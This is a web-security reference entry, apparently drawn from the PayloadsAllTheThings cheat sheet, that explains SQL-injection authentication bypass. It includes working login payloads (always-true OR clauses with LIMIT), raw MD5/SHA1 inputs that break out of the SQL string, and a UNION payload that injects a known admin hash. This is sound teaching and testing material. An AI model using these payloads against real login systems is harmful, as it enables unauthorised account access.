---
id: patt-sql-injection-authentication-bypass
name: SQL Injection — Authentication Bypass
description: In a standard authentication mechanism, users provide a username and password. The application typically checks these credentials against a database. For exampl
tags: [web, payloadsallthethings, sqli, sql-injection]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:SQL Injection/README.md
---

## Authentication Bypass

In a standard authentication mechanism, users provide a username and password. The application typically checks these credentials against a database. For example, a SQL query might look something like this:

```SQL
SELECT * FROM users WHERE username = 'user' AND password = 'pass';
```

An attacker can attempt to inject malicious SQL code into the username or password fields. For instance, if the attacker types the following in the username field:

```sql
' OR '1'='1'--
```

This payload is injecting an always true statement into the username field and comment the rest SQL query.
The attacker can write anything in the password field because the resulting SQL query will not check it anymore.

```SQL
SELECT * FROM users WHERE username = '' OR '1'='1'--' AND password = '';
```

Here, `'1'='1'` is always true, which means the query could return a valid user, effectively bypassing the authentication check.

:warning: In this case, the database will return an array of results because it will match every users in the table. This will produce an error in the server side since it was expecting only one result. By adding a `LIMIT` clause, you can restrict the number of rows returned by the query.

By submitting the following payload in the username field, you will log in as the first user in the database. Additionally, you can inject a payload in the password field while using the correct username to target a specific user.

```sql
' or 1=1 limit 1 --
```

:warning: Avoid using this payload indiscriminately, as it always returns true. It could interact with endpoints that may inadvertently delete sessions, files, configurations, or database data.

* [PayloadsAllTheThings/SQL Injection/Intruder/Auth_Bypass.txt](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/Intruder/Auth_Bypass.txt)

### Raw MD5 and SHA1

In PHP, if the optional `binary` parameter is set to true, then the `md5` digest is instead returned in raw binary format with a length of 16. Let's take this PHP code where the authentication is checking the MD5 hash of the password submitted by the user.

```php
sql = "SELECT * FROM admin WHERE pass = '".md5($password,true)."'";
```

An attacker can craft a payload where the result of the `md5($password,true)` function will contain a quote and escape the SQL context, for example with `' or 'SOMETHING`.

| Hash | Input                                   | Output (Raw)            | Payload |
| ---- | --------------------------------------- | ----------------------- | ------- |
| md5  | ffifdyop                                | `'or'6�]��!r,��b`       | `'or'`  |
| md5  | 129581926211651571912466741651878684928 | `ÚT0Do#ßÁ'or'8`         | `'or'`  |
| sha1 | 3fDf                                    | `Q�u'='�@�[�t�- o��_-!` | `'='`   |
| sha1 | 178374                                  | `ÜÛ¾}_ia!8Wm'/*´Õ`       | `'/*`   |
| sha1 | 17                                      | `Ùp2ûjww%6\`            | `\`     |

This behavior can be abused to bypass the authentication by escaping the context.

```php
sql1 = "SELECT * FROM admin WHERE pass = '".md5("ffifdyop", true)."'";
sql1 = "SELECT * FROM admin WHERE pass = ''or'6�]��!r,��b
'";
```

### Hashed Passwords

By 2025, applications almost never store plaintext passwords. Authentication systems instead use a representation of the password (a hash derived by a key-derivation function, often with a salt). That evolution changes the mechanics of some classic SQL injection (SQLi) bypasses: an attacker who injects rows via `UNION` must now supply values that match the stored representation the application expects, not the user's raw password.

Many naïve authentication flows perform these high-level steps:

* Query the database for the user record (e.g., `SELECT username, password_hash FROM users WHERE username = ?`).
* Receive the stored `password_hash` from the DB.
* Locally compute `hash(input_password)` using whatever algorithm is configured.
* Compare `stored_password_hash == hash(input_password)`.

If an attacker can inject an extra row into the result set (for example using `UNION`), they can make the application receive an attacker-controlled stored_password_hash. If that injected hash equals `hash(attacker_supplied_password)` as computed by the app, the comparison succeeds and the attacker is authenticated as the injected username.

```sql
admin' AND 1=0 UNION ALL SELECT 'admin', '161ebd7d45089b3446ee4e0d86dbcf92'--
```

* `AND 1=0`: to force the request to be false.
* `SELECT 'admin', '161ebd7d45089b3446ee4e0d86dbcf92'`: select as many columns as necessary, here 161ebd7d45089b3446ee4e0d86dbcf92 corresponds to `MD5("P@ssw0rd")`.

If the application computes `MD5("P@ssw0rd")` and that equals `161ebd7d45089b3446ee4e0d86dbcf92`, then supplying `"P@ssw0rd"` as the login password will pass the check.

This method fails if the app stores `salt` and `KDF(salt, password)`. A single injected static hash cannot match a per-user salted result unless the attacker also knows or controls the salt and KDF parameters.
